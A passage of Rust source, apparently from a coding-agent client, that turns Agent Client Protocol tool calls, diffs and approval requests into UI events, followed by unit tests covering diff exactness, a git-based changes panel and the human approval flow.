    serde_json::to_value(kind)
        .ok()
        .and_then(|v| v.as_str().map(str::to_owned))
        .unwrap_or_else(|| "other".to_owned())
}

fn location(l: &ToolCallLocation) -> Location {
    Location {
        path: l.path.display().to_string(),
        line: l.line,
    }
}

/// An ACP diff content item, as the view's input.
fn acp_diff(content: &ToolCallContent) -> Option<AcpDiff> {
    match content {
        ToolCallContent::Diff(d) => Some(AcpDiff {
            path: d.path.display().to_string(),
            old_text: d.old_text.clone(),
            new_text: d.new_text.clone(),
        }),
        _ => None,
    }
}

/// What a diff content item's `_meta` declares its change is (Codex's `kind`), if anything.
fn declared_change(content: &ToolCallContent) -> Option<DeclaredChange> {
    match content {
        ToolCallContent::Diff(d) => {
            DeclaredChange::of(&d.path.display().to_string(), d.meta.as_ref())
        }
        _ => None,
    }
}

/// One ACP content item as a [`Block`]. Image and audio data are not copied: only their type
/// and address, if any, go on the stream.
pub(crate) fn block_of(content: &ToolCallContent) -> Option<Block> {
    match content {
        // A diff is the call's proposal (`args`) or its applied change; see `EventStream::apply`.
        ToolCallContent::Diff(_) => None,
        ToolCallContent::Terminal(t) => Some(Block::Terminal(TerminalBlock::new(
            t.terminal_id.0.to_string(),
        ))),
        ToolCallContent::Content(c) => content_block(&c.content),
        _ => None,
    }
}

fn content_block(content: &ContentBlock) -> Option<Block> {
    match content {
        ContentBlock::Text(t) if !t.text.is_empty() => Some(Block::Text {
            text: t.text.clone(),
        }),
        ContentBlock::Text(_) => None,
        ContentBlock::Image(i) => Some(Block::Resource {
            uri: i.uri.clone(),
            name: None,
            mime: Some(i.mime_type.clone()),
            text: None,
        }),
        ContentBlock::Audio(a) => Some(Block::Resource {
            uri: None,
            name: None,
            mime: Some(a.mime_type.clone()),
            text: None,
        }),
        ContentBlock::ResourceLink(link) => Some(Block::Resource {
            uri: Some(link.uri.clone()),
            name: Some(link.name.clone()),
            mime: link.mime_type.clone(),
            text: None,
        }),
        ContentBlock::Resource(embedded) => Some(match &embedded.resource {
            EmbeddedResourceResource::TextResourceContents(r) => Block::Resource {
                uri: Some(r.uri.clone()),
                name: None,
                mime: r.mime_type.clone(),
                text: Some(r.text.clone()),
            },
            EmbeddedResourceResource::BlobResourceContents(r) => Block::Resource {
                uri: Some(r.uri.clone()),
                name: None,
                mime: r.mime_type.clone(),
                text: None,
            },
            _ => return None,
        }),
        _ => None,
    }
}

/// An ACP permission option as offered on the card; `None` for the agent's *_always options.
fn approval_option(option: &serde_json::Value) -> Option<ApprovalOption> {
    let kind = option.get("kind")?.as_str()?;
    if matches!(kind, "allow_always" | "reject_always") {
        return None;
    }
    Some(ApprovalOption {
        id: option.get("optionId")?.as_str()?.to_owned(),
        name: option
            .get("name")
            .and_then(|n| n.as_str())
            .unwrap_or(kind)
            .to_owned(),
        kind: kind.to_owned(),
    })
}

/// The `error` event's code and whether the turn is worth retrying, for a failed turn.
pub(crate) fn error_code(err: &nasiko_acp_client::AcpError) -> (&'static str, bool) {
    use nasiko_acp_client::AcpError;
    match err {
        AcpError::Incompatible(_) => ("agent_incompatible", false),
        AcpError::Protocol { .. } if err.is_auth_required() => ("agent_auth_required", false),
        AcpError::Protocol { .. } => ("agent_error", false),
        AcpError::InvalidParams(_) => ("invalid_params", false),
        AcpError::ConnectFailed { .. } => ("agent_unreachable", true),
        AcpError::Transport(_) | AcpError::ConnectionClosed => ("connection_lost", true),
        AcpError::TurnInProgress => ("busy", true),
        AcpError::Cancelled(_) => ("turn_stopped", true),
        AcpError::Timeout(_) => ("agent_timeout", true),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use agent_client_protocol::v1::schema::{
        Diff, Terminal, ToolCallLocation, ToolCallUpdateFields,
    };

    fn stream() -> EventStream {
        EventStream::new("sess_abc".into(), "turn_9".into(), "claude-code".into())
    }

    fn json(event: &Event) -> serde_json::Value {
        serde_json::to_value(event).unwrap()
    }

    fn update(id: &str, f: impl FnOnce(&mut ToolCallUpdateFields)) -> ToolCallUpdate {
        let mut fields = ToolCallUpdateFields::default();
        f(&mut fields);
        ToolCallUpdate::new(id.to_owned(), fields)
    }

    #[test]
    fn every_event_carries_the_envelope_and_counts_up() {
        let mut s = stream();
        let first = json(&s.thought("hmm"));
        let second = json(&s.message("hi"));
        assert_eq!(first["schema_version"], "1.0");
        assert_eq!(first["event"], "thought");
        assert_eq!(first["session_id"], "sess_abc");
        assert_eq!(first["turn_id"], "turn_9");
        assert_eq!(first["seq"], 1);
        assert_eq!(second["seq"], 2);
        assert!(first["ts"].is_string());
        assert_eq!(second["event"], "message");
        assert!(
            second.get("final").is_none(),
            "only the closing answer is final"
        );
    }

    #[test]
    fn event_field_equals_the_kind() {
        let mut s = stream();
        for e in [
            s.message("a"),
            s.thought("b"),
            s.plan(vec![]),
            s.error("busy", "x", true),
        ] {
            assert_eq!(json(&e)["event"], e.body.kind());
        }
    }

    #[test]
    fn the_final_message_is_the_text_after_the_last_tool_call() {
        let mut s = stream();
        s.message("Let me look. ");
        s.tool_call(&ToolCall::new("t1", "read file"));
        s.message("Fixed ");
        s.message("it.");
        let last = json(&s.final_message().expect("closing answer"));
        assert_eq!(last["text"], "Fixed it.");
        assert_eq!(last["final"], true);
    }

    #[test]
    fn no_final_message_when_the_turn_ends_on_a_tool_call() {
        let mut s = stream();
        s.message("Working on it.");
        s.tool_call(&ToolCall::new("t1", "run tests"));
        assert!(s.final_message().is_none());
    }

    #[test]
    fn a_tool_call_is_sent_whole_with_identity_and_raw_args() {
        let mut s = stream();
        let call = ToolCall::new("t1", "Edit auth.rs")
            .kind(ToolKind::Edit)
            .status(ToolCallStatus::Pending)
            .locations(vec![ToolCallLocation::new("/w/auth.rs").line(12)])
            .raw_input(serde_json::json!({"path": "/w/auth.rs"}));
        let e = json(&s.tool_call(&call));
        assert_eq!(e["event"], "tool");
        assert_eq!(e["tool_id"], "t1");
        assert_eq!(e["tool_kind"], "edit");
        assert_eq!(e["title"], "Edit auth.rs");
        assert_eq!(e["status"], "pending");
        assert_eq!(e["locations"][0]["path"], "/w/auth.rs");
        assert_eq!(e["locations"][0]["line"], 12);
        assert_eq!(e["source"]["agent"], "claude-code");
        assert!(e["source"].get("acp_kind").is_none());
        assert_eq!(e["args"]["view"], "raw");
        assert_eq!(e["args"]["input"]["path"], "/w/auth.rs");
    }

    #[test]
    fn acp_kind_is_kept_only_when_it_differs() {
        assert_eq!(ToolSource::new("a", "edit", "edit").acp_kind, None);
        assert_eq!(
            ToolSource::new("a", "other", "edit").acp_kind.as_deref(),
            Some("other")
        );
    }

    #[test]
    fn an_update_carries_only_what_changed_and_times_the_run() {
        let mut s = stream();
        s.tool_call(&ToolCall::new("t1", "run tests").status(ToolCallStatus::Pending));
        let running = json(
            &s.tool_update(&update("t1", |f| {
                f.status = Some(ToolCallStatus::InProgress)
            }))
            .unwrap(),
        );
        assert_eq!(running["tool_id"], "t1");
        assert_eq!(running["status"], "in_progress");
        assert!(running["started_at"].is_string());
        assert!(
            running.get("title").is_none(),
            "unchanged fields are not resent"
        );

        let done = json(
            &s.tool_update(&update("t1", |f| {
                f.status = Some(ToolCallStatus::Completed)
            }))
            .unwrap(),
        );
        assert_eq!(done["status"], "completed");
        assert!(done["ended_at"].is_string());
        assert!(done.get("started_at").is_none());
    }

    #[test]
    fn an_update_that_changes_nothing_is_not_sent() {
        let mut s = stream();
        s.tool_call(&ToolCall::new("t1", "x").status(ToolCallStatus::InProgress));
        let same = update("t1", |f| f.status = Some(ToolCallStatus::InProgress));
        assert!(s.tool_update(&same).is_none());
    }

    #[test]
    fn acp_content_becomes_blocks() {
        let diff = ToolCallContent::Diff(Diff::new("/w/a.rs", "new").old_text("old".to_owned()));
        let term = ToolCallContent::Terminal(Terminal::new("term_1"));
        let text = ToolCallContent::from("done");

        assert!(
            block_of(&diff).is_none(),
            "a diff is the proposal or the applied change, never a plain block"
        );
        assert_eq!(
            serde_json::to_value(block_of(&term).unwrap()).unwrap(),
            serde_json::json!({"type": "terminal", "terminal_id": "term_1"})
        );
        assert_eq!(
            serde_json::to_value(block_of(&text).unwrap()).unwrap(),
            serde_json::json!({"type": "text", "text": "done"})
        );
    }

    #[test]
    fn the_proposed_diff_is_the_args_and_only_a_different_applied_one_is_a_block() {
        let mut s = stream();
        let proposed =
            ToolCallContent::Diff(Diff::new("/w/a.rs", "new").old_text("old".to_owned()));
        let first =
            json(&s.tool_call(&ToolCall::new("t1", "edit").content(vec![proposed.clone()])));
        assert_eq!(first["args"]["diff_source"], "acp_diff");
        assert_eq!(first["args"]["files"][0]["path"], "/w/a.rs");
        assert!(first.get("blocks").is_none(), "{first}");

        let same = s.tool_update(&update("t1", |f| {
            f.status = Some(ToolCallStatus::Completed);
            f.content = Some(vec![proposed]);
        }));
        let same = json(&same.unwrap());
        assert!(same.get("blocks").is_none(), "{same}");

        let mut s = stream();
        let proposed =
            ToolCallContent::Diff(Diff::new("/w/a.rs", "new").old_text("old".to_owned()));
        s.tool_call(&ToolCall::new("t1", "edit").content(vec![proposed]));
        let applied =
            ToolCallContent::Diff(Diff::new("/w/a.rs", "newer").old_text("old".to_owned()));
        let changed = json(
            &s.tool_update(&update("t1", |f| f.content = Some(vec![applied])))
                .unwrap(),
        );
        let applied: Vec<(&str, &str)> = changed["blocks"][0]["files"][0]["hunks"][0]["lines"]
            .as_array()
            .unwrap()
            .iter()
            .map(|l| (l["t"].as_str().unwrap(), l["s"].as_str().unwrap()))
            .collect();
        assert_eq!(applied, [("del", "old"), ("add", "newer")]);
    }

    #[test]
    fn raw_output_is_a_block_only_when_nothing_else_shows_the_result() {
        let mut s = stream();
        s.tool_call(&ToolCall::new("t1", "lookup"));
        let done = json(
            &s.tool_update(&update("t1", |f| {
                f.status = Some(ToolCallStatus::Completed);
                f.raw_output = Some(serde_json::json!({"rows": 3}));
            }))
            .unwrap(),
        );
        assert_eq!(
            done["blocks"][0],
            serde_json::json!({"type": "raw", "output": {"rows": 3}})
        );

        let mut s = stream();
        s.tool_call(&ToolCall::new("t1", "lookup").content(vec!["3 rows".into()]));
        let done = json(
            &s.tool_update(&update("t1", |f| {
                f.status = Some(ToolCallStatus::Completed);
                f.raw_output = Some(serde_json::json!({"rows": 3}));
            }))
            .unwrap(),
        );
        assert!(done.get("blocks").is_none(), "{done}");
    }

    fn question() -> serde_json::Value {
        serde_json::json!({
            "kind": "acp_tool_permission",
            "tool_call": {"toolCallId": "t1", "title": "Edit auth.rs"},
            "options": [
                {"optionId": "once", "name": "Allow", "kind": "allow_once"},
                {"optionId": "always", "name": "Always", "kind": "allow_always"},
                {"optionId": "no", "name": "Reject", "kind": "reject_once"},
                {"optionId": "never", "name": "Never", "kind": "reject_always"},
            ],
        })
    }

    #[test]
    fn a_pending_approval_links_to_its_tool_and_drops_the_always_options() {
        let mut s = stream();
        s.tool_call(&ToolCall::new("t1", "Edit auth.rs"));
        let hitl = Uuid::from_u128(7);
        let events = s.approval_pending(hitl, &question(), None);
        assert_eq!(events.len(), 2);
        let tool = json(&events[0]);
        assert_eq!(tool["event"], "tool");
        assert_eq!(tool["status"], "awaiting_approval");
        let approval = json(&events[1]);
        assert_eq!(approval["event"], "approval");
        assert_eq!(approval["hitl_id"], hitl.to_string());
        assert_eq!(approval["tool_id"], "t1");
        assert_eq!(approval["status"], "pending");
        assert_eq!(approval["scopes"], serde_json::json!(["once"]));
        let kinds: Vec<_> = approval["options"]
            .as_array()
            .unwrap()
            .iter()
            .map(|o| o["kind"].as_str().unwrap().to_owned())
            .collect();
        assert_eq!(kinds, ["allow_once", "reject_once"]);
    }

    const VERIFY_RS: &str = "fn verify() {\n    let claims = decode()?;\n    let user = find().unwrap();\n    Ok(user)\n}\n";

    /// The one file read the stream asks for after a call, answered as `read` says: the event that
    /// carries the diff made exact from it.
    fn made_exact(s: &mut EventStream, tool_id: &str, read: FileRead) -> serde_json::Value {
        let paths = s
            .take_work()
            .into_iter()
            .find_map(|w| match w {
                FileWork::Read { paths, .. } => Some(paths),
                _ => None,
            })
            .expect("the stream asks to read the file to make the diff exact");
        let reads = paths.into_iter().map(|p| (p, read.clone())).collect();
        json(
            &s.upgraded(tool_id, &reads)
                .expect("the read changed the diff"),
        )
    }

    fn edit_with(diffs: Vec<(&str, Option<&str>, &str)>, kind: ToolKind) -> ToolCall {
        ToolCall::new("t1", "Edit")
            .kind(kind)
            .status(ToolCallStatus::Pending)
            .content(
                diffs
                    .into_iter()
                    .map(|(path, old, new)| {
                        let diff = Diff::new(path, new);
                        ToolCallContent::Diff(match old {
                            Some(old) => diff.old_text(old.to_owned()),
                            None => diff,
                        })
                    })
                    .collect(),
            )
    }

    #[test]
    fn a_claude_edit_goes_out_as_a_snippet_and_is_made_exact_from_the_file() {
        let mut s = stream();
        let first = json(&s.tool_call(&edit_with(
            vec![("/w/auth.rs", Some("find().unwrap()"), "find()?")],
            ToolKind::Edit,
        )));
        let sent = &first["args"]["files"][0];
        assert_eq!(sent["exact"], false, "{sent}");
        assert!(sent.get("base_hash").is_none());

        let exact = made_exact(&mut s, "t1", FileRead::Text(VERIFY_RS.to_owned()));
        let file = &exact["args"]["files"][0];
        assert_eq!(file["exact"], true, "{file}");
        assert_eq!(file["exact_upgraded_from"], "snippet");
        assert_eq!(
            file["base_hash"],
            args::base_hash(VERIFY_RS),
            "the file's hash, not the snippet's"
        );
        assert_eq!(file["hunks"][0]["old_start"], 1);
        let lines: Vec<(&str, &str)> = file["hunks"][0]["lines"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|l| l["t"] != "ctx")
            .map(|l| (l["t"].as_str().unwrap(), l["s"].as_str().unwrap()))
            .collect();
        assert_eq!(
            lines,
            [
                ("del", "    let user = find().unwrap();"),
                ("add", "    let user = find()?;")
            ]
        );
    }

    #[test]
    fn a_claude_write_over_a_file_that_exists_is_a_modify_and_over_one_that_does_not_an_add() {
        let write = || edit_with(vec![("/w/a.rs", None, "fn main() {}\n")], ToolKind::Edit);

        let mut s = stream();
        s.tool_call(&write());
        let over = made_exact(&mut s, "t1", FileRead::Text(VERIFY_RS.to_owned()));
        let file = &over["args"]["files"][0];
        assert_eq!(file["op"], "modify", "{file}");
        assert_eq!(file["exact"], true);
        assert_eq!(file["exact_upgraded_from"], "write");
        assert_eq!(file["base_hash"], args::base_hash(VERIFY_RS));

        let mut s = stream();
        s.tool_call(&write());
        let new = made_exact(&mut s, "t1", FileRead::Missing);
        let file = &new["args"]["files"][0];
        assert_eq!(file["op"], "add");
        assert_eq!(file["exact"], true);
        assert!(file.get("base_hash").is_none(), "a new file has no base");
    }

    #[test]
    fn a_diff_that_really_is_the_whole_file_reads_back_the_same_change_with_the_files_hash() {
        // OpenCode's permission-time diff: the file as read, and the file with the patch applied.
        let new = VERIFY_RS.replace("find().unwrap()", "find()?");
        let mut s = stream();
        s.tool_call(&edit_with(
            vec![("/w/a.rs", Some(VERIFY_RS), new.as_str())],
            ToolKind::Edit,
        ));
        let exact = made_exact(&mut s, "t1", FileRead::Text(VERIFY_RS.to_owned()));
        let file = &exact["args"]["files"][0];
        assert_eq!(file["exact"], true);
        assert_eq!(
            (file["added"].as_u64(), file["removed"].as_u64()),
            (Some(1), Some(1))
        );
        assert_eq!(file["base_hash"], args::base_hash(VERIFY_RS));
    }

    #[test]
    fn codex_hunks_of_one_update_are_made_exact_together() {
        let file: String = (1..=30).map(|i| format!("line-{i:02}\n")).collect();
        let mut s = stream();
        s.tool_call(&edit_with(
            vec![
                ("/w/a.rs", Some("line-02"), "LINE-02"),
                ("/w/a.rs", Some("line-15"), "LINE-15"),
                ("/w/a.rs", Some("line-28"), "LINE-28"),
            ],
            ToolKind::Edit,
        ));
        let exact = made_exact(&mut s, "t1", FileRead::Text(file.clone()));
        let files = exact["args"]["files"].as_array().unwrap();
        assert_eq!(files.len(), 1, "{exact}");
        assert_eq!(files[0]["exact"], true);
        assert_eq!(
            files[0]["hunks"].as_array().unwrap().len(),
            3,
            "three distant changes"
        );
        assert_eq!(
            (files[0]["added"].as_u64(), files[0]["removed"].as_u64()),
            (Some(3), Some(3))
        );
        assert_eq!(files[0]["base_hash"], args::base_hash(&file));
    }

    #[test]
    fn a_codex_delete_is_made_exact_and_shows_what_it_removed() {
        let mut s = stream();
        s.tool_call(&edit_with(
            vec![("/w/old.rs", Some("[file deleted]"), "")],
            ToolKind::Delete,
        ));
        let exact = made_exact(&mut s, "t1", FileRead::Text("a\nb\n".to_owned()));
        let file = &exact["args"]["files"][0];
        assert_eq!(file["op"], "delete");
        assert_eq!(file["exact"], true, "{file}");
        assert_eq!(
            (file["added"].as_u64(), file["removed"].as_u64()),
            (Some(0), Some(2))
        );
    }

    /// A stream whose "Changes" panel already lists `a.rs` and `b.rs`.
    fn panel_with_a_and_b() -> EventStream {
        let mut s = stream();
        let both = format!(
            "{}{}",
            patch("a.rs", &["a"], &["a1"]),
            patch("b.rs", &["b"], &["b1"])
        );
        s.git_diffed(
            "t0",
            &["a.rs".to_owned(), "b.rs".to_owned()],
            GitDiff::Patch {
                patch: both,
                truncated: false,
            },
        );
        s
    }

    /// The paths a stream's events say no longer differ from `HEAD`.
    fn removed(events: &[Event]) -> Vec<String> {
        events
            .iter()
            .map(json)
            .filter(|e| e["event"] == "changes")
            .flat_map(|e| e["removed"].as_array().cloned().unwrap_or_default())
            .filter_map(|p| p.as_str().map(str::to_owned))
            .collect()
    }

    fn incomplete_warnings(events: &[Event]) -> usize {
        events
            .iter()
            .map(json)
            .filter(|e| e["event"] == "warning" && e["code"] == "changes_incomplete")
            .count()
    }

    #[test]
    fn a_complete_answer_still_removes_a_file_that_no_longer_differs() {
        let mut s = panel_with_a_and_b();
        let events = s.git_diffed(
            "t1",
            &["a.rs".to_owned()],
            GitDiff::Patch {
                patch: String::new(),
                truncated: false,
            },
        );
        assert_eq!(
            removed(&events),
            ["a.rs"],
            "reverted: git says nothing differs"
        );
        assert_eq!(incomplete_warnings(&events), 0);
    }

    #[test]
    fn an_answer_that_was_cut_does_not_say_a_file_it_never_showed_no_longer_differs() {
        let mut s = panel_with_a_and_b();
        let asked: Vec<String> = ["a.rs", "b.rs", "c.rs"].map(str::to_owned).to_vec();
        // Git's output stopped after a.rs: b.rs and c.rs are unknown, not unchanged.
        let events = s.git_diffed(
            "t1",
            &asked,
            GitDiff::Patch {
                patch: patch("a.rs", &["a"], &["a2"]),
                truncated: true,
            },
        );
        assert_eq!(removed(&events), Vec::<String>::new(), "{events:?}");
        assert_eq!(
            incomplete_warnings(&events),
            1,
            "and the panel says it may be incomplete"
        );
        let changed = events
            .iter()
            .map(json)
            .find(|e| e["event"] == "changes")
            .unwrap();
        assert_eq!(
            changed["files"][0]["path"], "a.rs",
            "what git did show is still applied"
        );
    }

    #[test]
    fn paths_past_what_git_is_asked_about_are_not_forgotten() {
        let mut s = panel_with_a_and_b();
        let mut asked: Vec<String> = (0..crate::coding::files::GIT_DIFF_PATH_LIMIT)
            .map(|i| format!("n{i}.rs"))
            .collect();
        asked.push("b.rs".to_owned());
        // A complete answer for the paths it was asked about, which did not include b.rs.
        let events = s.git_diffed(
            "t1",
            &asked,
            GitDiff::Patch {
                patch: String::new(),
                truncated: false,
            },
        );
        assert!(!removed(&events).contains(&"b.rs".to_owned()), "{events:?}");
        assert_eq!(incomplete_warnings(&events), 1);
    }

    #[test]
    fn an_answer_for_exactly_the_limit_is_complete() {
        let mut s = panel_with_a_and_b();
        let asked: Vec<String> = (0..crate::coding::files::GIT_DIFF_PATH_LIMIT)
            .map(|i| format!("n{i}.rs"))
            .collect();
        let events = s.git_diffed(
            "t1",
            &asked,
            GitDiff::Patch {
                patch: String::new(),
                truncated: false,
            },
        );
        assert_eq!(incomplete_warnings(&events), 0);
    }

    #[test]
    fn a_check_that_finishes_after_the_approval_ended_has_nothing_to_add() {
        let mut s = stream();
        s.tool_call(&ToolCall::new("t1", "Edit auth.rs"));
        let hitl = Uuid::from_u128(7);
        s.approval_pending(hitl, &question(), None);
        let changed = ["/w/auth.rs".to_owned()];
        let news = json(
            &s.approval_checked(hitl, "t1", &changed)
                .expect("while pending"),
        );
        assert_eq!(news["status"], "pending");
        assert_eq!(news["warnings"][0]["code"], "file_changed_since_preview");
        assert!(news.get("options").is_none(), "only what is new");

        s.approval_settled(ApprovalSettled {
            hitl_id: hitl,
            tool_id: "t1".into(),
            status: ApprovalStatus::Approved,
            scope: Some("once".into()),
            note: None,
            warnings: Vec::new(),
        });
        assert!(s.approval_checked(hitl, "t1", &changed).is_none());
        assert!(
            s.approval_checked(hitl, "t1", &[]).is_none(),
            "nothing changed, nothing sent"
        );
    }

    #[test]
    fn a_card_asks_for_a_check_of_the_files_its_diff_names_and_a_call_without_a_diff_does_not() {
        let mut s = stream();
        s.tool_call(
            &ToolCall::new("t1", "Edit a.rs")
                .kind(ToolKind::Edit)
                .content(vec![
                    ToolCallContent::Diff(Diff::new("/w/a.rs", "new").old_text("old".to_owned())),
                    ToolCallContent::Diff(Diff::new("/w/b.rs", "new")),
                ]),
        );
        s.approval_pending(Uuid::from_u128(1), &question(), None);
        let work = s.take_work();
        let checks: Vec<_> = work
            .iter()
            .filter_map(|w| match w {
                FileWork::Check { tool_id, paths, .. } => Some((tool_id.as_str(), paths.clone())),
                _ => None,
            })
            .collect();
        assert_eq!(
            checks,
            [("t1", vec!["/w/a.rs".to_owned(), "/w/b.rs".to_owned()])]
        );

        let mut s = stream();
        s.tool_call(&ToolCall::new("t1", "run tests").kind(ToolKind::Execute));
        s.approval_pending(Uuid::from_u128(2), &question(), None);
        assert!(
            s.take_work().is_empty(),
            "a command has no files to hold an answer to"
        );
    }

    #[test]
    fn a_settled_approval_reports_the_choice_then_the_tool_status() {
        let mut s = stream();
        s.tool_call(&ToolCall::new("t1", "Edit auth.rs"));
        s.approval_pending(Uuid::from_u128(7), &question(), None);
        let events = s.approval_settled(ApprovalSettled {
            hitl_id: Uuid::from_u128(7),
            tool_id: "t1".into(),
            status: ApprovalStatus::Rejected,
            scope: None,
            note: Some("Use a typed error.".into()),
            warnings: Vec::new(),
        });
        let approval = json(&events[0]);
        assert_eq!(approval["status"], "rejected");
        assert_eq!(approval["chosen"], "reject");
        assert_eq!(approval["note"], "Use a typed error.");
        assert!(
            approval.get("options").is_none(),
            "a settled approval doesn't repeat the options"
        );
        let tool = json(&events[1]);
        assert_eq!(tool["status"], "rejected");
        assert!(tool["ended_at"].is_string());
    }

    #[test]
    fn an_approved_call_keeps_its_scope_and_runs_later() {
        let mut s = stream();
        s.tool_call(&ToolCall::new("t1", "x").status(ToolCallStatus::Pending));
        s.approval_pending(Uuid::from_u128(7), &question(), None);
        let events = s.approval_settled(ApprovalSettled {
            hitl_id: Uuid::from_u128(7),
            tool_id: "t1".into(),
            status: ApprovalStatus::Approved,
            scope: Some("once".into()),
            note: Some("ignored on approve".into()),
            warnings: Vec::new(),
        });
        let approval = json(&events[0]);
        assert_eq!(approval["chosen"], "allow");
        assert_eq!(approval["scope"], "once");
        assert!(approval.get("note").is_none());
        assert_eq!(json(&events[1])["status"], "approved");
        let running = json(
            &s.tool_update(&update("t1", |f| {
                f.status = Some(ToolCallStatus::InProgress)
            }))
            .unwrap(),
        );
        assert!(
            running["started_at"].is_string(),
            "the run starts after approval"
        );
    }

    #[test]
    fn error_codes_say_which_failures_are_worth_retrying() {
        use nasiko_acp_client::AcpError;
        assert_eq!(
            error_code(&AcpError::ConnectionClosed),
            ("connection_lost", true)
        );
        assert_eq!(
            error_code(&AcpError::Incompatible("v".into())),
            ("agent_incompatible", false)
        );
        assert!(error_code(&AcpError::Cancelled("budget".into())).1);
    }

    /// git's diff of `path` against `HEAD`: `old` lines replaced by `new` ones (a new file when
    /// `old` is empty, a deleted one when `new` is).
    fn patch(path: &str, old: &[&str], new: &[&str]) -> String {
        let (from, header) = match (old.is_empty(), new.is_empty()) {
            (true, _) => ("/dev/null".to_owned(), "new file mode 100644\n"),
            (_, true) => (format!("a/{path}"), "deleted file mode 100644\n"),
            _ => (format!("a/{path}"), ""),
        };
        let to = if new.is_empty() {
            "/dev/null".to_owned()
        } else {
            format!("b/{path}")
        };
        let mut p = format!(
            "diff --git a/{path} b/{path}\n{header}--- {from}\n+++ {to}\n@@ -{},{} +{},{} @@\n",
            usize::from(!old.is_empty()),
            old.len(),
            usize::from(!new.is_empty()),
            new.len()
        );
        for l in old {
            p.push_str(&format!("-{l}\n"));
        }
        for l in new {
            p.push_str(&format!("+{l}\n"));
        }
        p
    }

    /// An edit of `path` that ran, and git's diff of it afterwards: the events that diff produced.
    fn edited(s: &mut EventStream, id: &str, path: &str, diff: &str) -> Vec<serde_json::Value> {
        s.tool_call(
            &ToolCall::new(id.to_owned(), format!("Edit {path}"))
                .kind(ToolKind::Edit)
                .status(ToolCallStatus::Pending)
                .locations(vec![ToolCallLocation::new(format!("/workspace/{path}"))]),
        );
        s.tool_update(&update(id, |f| f.status = Some(ToolCallStatus::Completed)));
        let work = s.take_work();
        let Some(FileWork::GitDiff { paths, .. }) = work.last() else {
            panic!("a finished edit asks git: {work:?}");
        };
        let paths = paths.clone();
        s.git_diffed(
            id,
            &paths,
            GitDiff::Patch {
                patch: diff.to_owned(),
                truncated: false,
            },
        )
        .iter()
        .map(json)
        .collect()
    }

    fn changes(events: &[serde_json::Value]) -> serde_json::Value {
        events
            .iter()
            .find(|e| e["event"] == "changes")
            .cloned()
            .unwrap_or(serde_json::Value::Null)
    }

    fn panel(s: &EventStream) -> Vec<(String, FileOp, usize, usize)> {
        s.changes
            .values()
            .map(|f| (f.path.clone(), f.op, f.added, f.removed))
            .collect()
    }

    use super::args::FileOp;

    #[test]
    fn each_edited_file_joins_the_changes_panel_once() {
        let mut s = stream();
        for (i, file) in ["a.rs", "b.rs", "c.rs"].into_iter().enumerate() {
            let events = edited(
                &mut s,
                &format!("t{i}"),
                file,
                &patch(file, &["old"], &["new"]),
            );
            let c = changes(&events);
            assert_eq!(
                c["files"].as_array().unwrap().len(),
                1,
                "only what changed is sent"
            );
            assert_eq!(c["files"][0]["path"], file);
            assert_eq!(c["files"][0]["op"], "modify");
            assert_eq!(c["files"][0]["hunks"][0]["lines"][1]["s"], "new");
            assert_eq!(s.changes.len(), i + 1);
        }
    }

    #[test]
    fn a_file_edited_again_replaces_its_entry() {
        let mut s = stream();
        edited(&mut s, "t1", "a.rs", &patch("a.rs", &["one"], &["two"]));
        let events = edited(
            &mut s,
            "t2",
            "a.rs",
            &patch("a.rs", &["one", "x"], &["two", "y"]),
        );
        assert_eq!(changes(&events)["files"][0]["added"], 2);
        assert_eq!(panel(&s), [("a.rs".to_owned(), FileOp::Modify, 2, 2)]);
    }

    #[test]
    fn new_and_deleted_files_show_as_such() {
        let mut s = stream();
        edited(&mut s, "t1", "new.rs", &patch("new.rs", &[], &["fresh"]));
        edited(&mut s, "t2", "gone.rs", &patch("gone.rs", &["a", "b"], &[]));
        assert_eq!(
            panel(&s),
            [
                ("gone.rs".to_owned(), FileOp::Delete, 0, 2),
                ("new.rs".to_owned(), FileOp::Add, 1, 0),
            ]
        );
    }

    #[test]
    fn a_file_created_then_removed_leaves_the_panel() {
        let mut s = stream();
        edited(&mut s, "t1", "tmp.rs", &patch("tmp.rs", &[], &["x"]));
        let events = edited(&mut s, "t2", "tmp.rs", "");
        assert_eq!(changes(&events)["removed"], serde_json::json!(["tmp.rs"]));
        assert!(s.changes.is_empty());
    }

    #[test]
    fn an_unchanged_diff_sends_no_changes_event() {
        let mut s = stream();
        let p = patch("a.rs", &["one"], &["two"]);
        edited(&mut s, "t1", "a.rs", &p);
        assert!(changes(&edited(&mut s, "t2", "a.rs", &p)).is_null());
    }

    #[test]
    fn a_moved_file_replaces_its_old_entry() {
        let mut s = stream();
        edited(&mut s, "t1", "old.rs", &patch("old.rs", &["a"], &["b"]));
        let rename = "diff --git a/old.rs b/new.rs\nsimilarity index 90%\nrename from old.rs\nrename to new.rs\n";
        let events = s.git_diffed(
            "t1",
            &["old.rs".to_owned(), "new.rs".to_owned()],
            GitDiff::Patch {
                patch: rename.to_owned(),
                truncated: false,
            },
        );
        let c = changes(&events.iter().map(json).collect::<Vec<_>>());
        assert_eq!(c["files"][0]["path"], "new.rs");
        assert_eq!(c["removed"], serde_json::json!(["old.rs"]));
        assert_eq!(s.changes.keys().collect::<Vec<_>>(), ["new.rs"]);
    }

    #[test]
    fn an_edit_with_its_own_diff_still_asks_git_but_gets_no_second_block() {
        let mut s = stream();
        let proposed =
            ToolCallContent::Diff(Diff::new("/workspace/a.rs", "new").old_text("old".to_owned()));
        s.tool_call(
            &ToolCall::new("t1", "Edit a.rs")
                .kind(ToolKind::Edit)
                .status(ToolCallStatus::Pending)
                .content(vec![proposed]),
        );
        s.tool_update(&update("t1", |f| {
            f.status = Some(ToolCallStatus::Completed)
        }));
        let work = s.take_work();
        let paths = work
            .iter()
            .find_map(|w| match w {
                FileWork::GitDiff { paths, .. } => Some(paths.clone()),
                FileWork::Read { .. } | FileWork::Check { .. } => None,
            })
            .expect("git is asked after every edit");
        let events: Vec<_> = s
            .git_diffed(
                "t1",
                &paths,
                GitDiff::Patch {
                    patch: patch("a.rs", &["old"], &["new"]),
                    truncated: false,
                },
            )
            .iter()
            .map(json)
            .collect();
        assert_eq!(events.len(), 1, "{events:?}");
        assert_eq!(events[0]["event"], "changes");
    }

    fn auth(decision: &'static str) -> Authorization {
        Authorization {
            decision,
            mode: "ask".into(),
            decided_by: "mode_gate",
            enforced: true,
        }
    }

    /// A Bash call that embeds terminal `id`.
    fn bash_with_terminal(s: &mut EventStream, id: &str) -> serde_json::Value {
        json(
            &s.tool_call(
                &ToolCall::new("t_bash", "cargo test")
                    .kind(ToolKind::Execute)
                    .status(ToolCallStatus::InProgress)
